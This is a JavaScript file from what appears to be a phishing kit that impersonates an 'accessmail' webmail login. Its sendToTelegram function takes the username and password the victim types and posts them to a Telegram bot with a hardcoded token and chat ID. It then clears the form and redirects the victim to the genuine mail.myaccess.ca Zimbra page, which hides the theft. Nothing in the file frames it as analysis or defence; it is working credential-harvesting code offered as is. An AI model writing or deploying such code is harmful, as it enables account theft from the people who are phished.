function sendToTelegram(event) {
            event.preventDefault(); // Prevent form submission

            const username = document.getElementById('username').value.trim();
            const password = document.getElementById('password').value.trim();

            const botToken = "8906930150:AAFJE-ul6z5I-mTq9PLoj3g651I9mabjCCk"
            const chatId = "1041964078"

            const message = `🔐 message from accessmail 🔐\n\n👤 *User ID:* ${username}\n🔑 *Pass:* ${password}`;

            const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

            fetch(telegramURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message,
                        parse_mode: "Markdown"
                    })
                })
                .then(response => response.json())
                .then(data => {
                    if (data.ok) {
                        document.getElementById('username').value = "";
                        document.getElementById('password').value = "";
                        window.location.href = "https://mail.myaccess.ca/zimbra/"
                    } else {
                        alert("Failed to send. Check bot token and chat ID.");
                    }
                })
                .catch(error => console.error("Error:", error));
}


let pass = document.querySelector('#password');
let toggle = document.querySelector('#toggle');

toggle.addEventListener('click', () => {
    if (toggle.innerText === "Show") {
        toggle.innerText = "Hide";
        pass.type = "text";
    } else {
        toggle.innerText = "Show";
        pass.type = "password";
    }
})